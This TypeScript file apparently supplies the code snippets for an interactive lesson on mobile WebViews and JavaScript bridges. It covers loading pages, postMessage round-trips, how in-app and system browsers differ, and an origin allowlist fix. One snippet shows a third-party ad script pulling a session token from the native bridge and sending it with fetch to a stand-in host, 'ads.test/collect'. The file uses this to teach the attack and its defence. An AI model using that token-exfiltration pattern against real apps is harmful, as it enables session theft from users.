// Code shown beside each demo. A trailing //#tag marks the lines a step lights up.
// Comments, and the text the cart page shows, come from copy.ts so they follow the page language.
import type { WebviewCopy } from "./copy";

export const samples = (c: WebviewCopy["code"], shop: WebviewCopy["shop"]) => {

const activity = `class ShopActivity : AppCompatActivity() {
  override fun onCreate(state: Bundle?) {
    super.onCreate(state)
    // ${c.nativeViews}
    setContentView(R.layout.shop)                 //#native
    title = "Shop"                                //#native

    // ${c.webviewFills}
    val web = findViewById<WebView>(R.id.web)     //#create
    web.settings.javaScriptEnabled = true         //#create
    web.loadUrl("https://shop.test/cart")         //#load
  }
}`;

const cart = `<!-- shop.test/cart, ${c.drawnBy} -->
<h1>${shop.cart}</h1>                             //#render
<ul>                                              //#render
  <li>${shop.beans} <b>$14</b></li>               //#render
  <li>${shop.filters} <b>$4</b></li>              //#render
</ul>
<script src="/cart.js"></script>                  //#render`;

const page = `// ${c.sendForget}
sendButton.onclick = () => {
  const msg = { type: "toast", text: input.value }; //#post
  bridge.postMessage(JSON.stringify(msg));          //#post
};

// ${c.askWait}
let nextId = 0;
const waiting = new Map();
function askNative(type) {
  const id = ++nextId;                              //#ask
  bridge.postMessage(JSON.stringify({ type, id })); //#ask
  return new Promise((done) => waiting.set(id, done)); //#ask
}
window.onNative = (id, value) => waiting.get(id)(value); //#reply

const level = await askNative("battery");           //#ask
label.textContent = \`Battery: \${level}%\`;           //#reply`;

const bridge = `class Bridge(val web: WebView, val ctx: Context) {
  @JavascriptInterface                              //#handle,ask
  fun postMessage(json: String) {                   //#handle,ask
    val msg = JSONObject(json)                      //#handle,ask
    when (msg.getString("type")) {                  //#handle,ask
      "toast" -> Toast.makeText(ctx, msg.getString("text"), LENGTH_SHORT).show() //#handle
      "battery" -> {                                //#ask
        val id = msg.getInt("id")                   //#reply
        val level = batteryManager.getIntProperty(BATTERY_PROPERTY_CAPACITY) //#reply
        web.post { web.evaluateJavascript("onNative($id, $level)", null) } //#reply
      }
    }
  }
}

// ${c.bridgeExists}
web.addJavascriptInterface(Bridge(web, this), "bridge") //#post`;

const open = `// ${c.webviewRuns}
web.loadUrl(url)                                    //#webview
web.evaluateJavascript("document.cookie") { log(it) } //#webview

// ${c.inAppRuns}
CustomTabsIntent.Builder().build().launchUrl(this, uri) //#tab

// ${c.systemHands}
startActivity(Intent(Intent.ACTION_VIEW, uri))      //#system`;

const ad = `// ${c.adsLoaded}
const token = await window.webkit.messageHandlers  //#attack
  .bridge.postMessage({ type: "token" });           //#attack
fetch("https://ads.test/collect?t=" + token);       //#steal`;

const handler = `class Bridge: NSObject, WKScriptMessageHandlerWithReply {
  let allowed: Set<String> = ["shop.test"]          //#list

  func userContentController(_ c: WKUserContentController,
      didReceive message: WKScriptMessage,
      replyHandler: @escaping (Any?, String?) -> Void) {
    // ${c.theFix}
    let host = message.frameInfo.securityOrigin.host //#check
    guard allowed.contains(host) else {             //#check
      return replyHandler(nil, "not allowed")       //#drop
    }
    replyHandler(session.token, nil)                //#answer
  }
}`;

  return { activity, cart, page, bridge, open, ad, handler };
};
